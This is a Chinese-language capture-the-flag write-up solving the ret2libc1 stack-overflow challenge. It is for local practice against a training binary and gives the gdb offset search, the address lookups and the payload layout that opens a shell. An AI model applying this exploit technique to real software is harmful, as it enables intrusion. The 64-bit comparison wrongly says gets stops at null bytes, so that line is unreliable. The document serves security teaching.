# 第 4 题 · ret2libc1

> 题目来源：[ctf-wiki/ctf-challenges · ret2libc1](https://github.com/ctf-wiki/ctf-challenges/tree/master/pwn/linux/user-mode/stackoverflow/ret2libc/ret2libc1)
> 教程：[CTF-Wiki · 基础 ROP · ret2libc 例 1](https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/basic-rop/#ret2libc)
> 纯本地教学，不连接任何真实目标。

## 1. 题目与源码

| 文件 | 说明 |
|---|---|
| `ret2libc1.c` | 原题源码（题库提供） |
| `ret2libc1` | 原版 32 位二进制 |
| `exploit_ret2libc1.py` | 我的脚本（`system@plt` 和 `/bin/sh` 都从 ELF 取） |
| `reference/exploit.py` | 题库参考答案（地址写死） |

```c
char *shell = "/bin/sh";      // ← 字符串 "/bin/sh" 在 .rodata，0x08048720
char buf2[100];

void secure(void) {
    ...
    if (input == secretcode)
        system("shell!?");    // ← 注意：不是 /bin/sh，是 "shell!?"
}

int main(void) {
    char buf1[100];
    printf("RET2LIBC >_<\n");
    gets(buf1);               // ← 溢出点
}
```

这题的关键是：**程序里没有现成的 `system("/bin/sh")` 可用**，
但 `system` 在 PLT 里有表项（因为 `secure()` 引用了它），`"/bin/sh"` 字符串也在程序里。
所以不需要泄漏 libc 地址——两样东西都在二进制里。

## 2. 保护

```
Arch:     i386-32-little
RELRO:    Partial RELRO
Stack:    No canary found
NX:       NX enabled
PIE:      No PIE (0x8048000)
```

## 3. 原理：cdecl 的栈布局

32 位是 cdecl 调用约定：参数从右往左**压栈**，由调用方 cleanup。
所以"用返回地址调用一个函数"，栈上必须摆成：

```
        ...            ← 溢出填充
[返回地址]              ← 这里放 system@plt
[假返回地址]            ← system 执行完会 ret 到这里，用不上，随便填
[参数 1]               ← "/bin/sh" 的地址
```

这就是为什么 payload 是 `112 + p32(system_plt) + b'b'*4 + p32(binsh)`，
中间那 4 字节**不能省**，否则 `"/bin/sh"` 会被当成返回地址，参数就错位了。

（如果 SROP / ret2csu 之类进阶手法才需要凑更复杂的布局，本题不需要。）

## 4. 两个地址从哪来

```bash
# ① system 的 PLT 表项
readelf -r ret2libc1 | grep -i system
objdump -d ret2libc1 | grep -A2 '<system@plt>'
python3 -c "
from pwn import *; context.log_level='error'
print(hex(ELF('./ret2libc1').plt['system']))"     # 0x8048460

# ② "/bin/sh" 字符串
strings -t x ret2libc1 | grep '/bin/sh'           # 720 /bin/sh
ROPgadget --binary ret2libc1 --string '/bin/sh'   # 0x08048720
```

> 文件偏移 `0x720` + 基址 `0x8048000` = `0x8048720`。

脚本里用 `elf.plt['system']` 和 `elf.search(b'/bin/sh')`，不写死。

## 5. 偏移 = 112

```bash
ulimit -c unlimited
cd /tmp && cp /mnt/e/ROP/answer/04-ret2libc1/ret2libc1 .
python3 -c "
from pwn import *
p = process('./ret2libc1'); p.recv(timeout=2)
p.sendline(cyclic(200)); p.wait()"
gdb -nx -q -batch ./ret2libc1 core -ex 'printf "EIP=%#x\n",$eip'
python3 -c "from pwn import cyclic_find; print(cyclic_find(0x62616164))"   # 112
```

## 6. 脚本与运行

```bash
cd answer/04-ret2libc1
python3 exploit_ret2libc1.py
```

实测输出：

```
[+] system@plt = 0x8048460
[+] "/bin/sh"  = 0x8048720
[*] payload 长度 = 124
$ id
uid=1000(roya) ...
```

payload 结构（124 字节）：

```
┌──────────┬──────────────┬────────┬──────────────┐
│ 'a'×112  │ system@plt   │ 'b'×4  │ binsh 地址   │
└──────────┴──────────────┴────────┴──────────────┘
             返回地址      假返回地址   参数 1
```

## 7. 这题一个很隐蔽的坑：自动化时会"偶尔失败"

如果脚本用管道把 payload 和后续命令一起灌进去，会**间歇性**失败：
进程没有正常退出，而是被信号杀掉，输出只剩一个换行。

原因不是栈对齐，而是两件事叠加：

1. 靶机的 stdin 是行缓冲，`gets` 可能把管道里**已经到达的两行**一次性读进 stdio 缓冲；
2. `/bin/sh` 起来后，fd 0 里已经没有数据了 → 立刻 EOF 退出；
3. `system()` 返回，返回到我们的假返回地址 `0x62626262` → **SIGSEGV**。

验证方法：只发 payload，等 0.4 秒再看进程是否还活着——

```
run0..run5: 进程存活，输出=b'\nLATE_OK\n'    （6/6 存活）
```

所以：**手动 `p.interactive()` 交互没问题；写自动化脚本时，发命令前先 `time.sleep(0.3~0.5)`。**
`answer/verify_all.py` 里就是这么处理的。

## 8. 坑（续）

1. **假返回地址不能省**，省了就变成 `system(0x62626262 当参数)`，必崩。
2. 本题 `secure()` 里调的是 `system("shell!?")`，**不是** `/bin/sh`，别以为跳 `secure` 就能拿 shell。
3. `Partial RELRO`：`system@plt` 可用；若 `Full RELRO` 且二进制里没 `system`，就得走 ret2libc3 的泄漏路线。

## 9. 从 1 到 3 的递进（对照理解）

| 题 | 给了什么 | 缺什么 | 怎么补 |
|---|---|---|---|
| ret2libc1（本题） | `system@plt` + `"/bin/sh"` | 无 | 直接拼栈 |
| ret2libc2 | `system@plt`，**没有** `"/bin/sh"` | 字符串 | 先 `gets(buf2)` 写入 `/bin/sh`，再调用 `system(buf2)` |
| ret2libc3 | 两样都**没有** | 地址 | 先 `puts` 泄漏 libc 函数地址，算 libc 基址，再取 `system` 和 `/bin/sh` |

## 10. 32 位 / 64 位差异

| | 32 位（本题） | 64 位 |
|---|---|---|
| 传参 | 栈上传，`[ret][假ret][arg]` | 寄存器：需要 `pop rdi; ret` 把 `/bin/sh` 放进 rdi |
| 假返回地址 | 必需 4 字节占位 | 同样需要（`ret` 后 8 字节） |
| 栈对齐 | 基本可忽略 | `system` 前需 16 字节对齐，常在链首垫一个 `ret` |
| 地址 | `p32(0x8048460)` 无 `\x00` | `p64` 自带 `\x00`，`gets` 会截断 → 换 `read` 或分段写 |
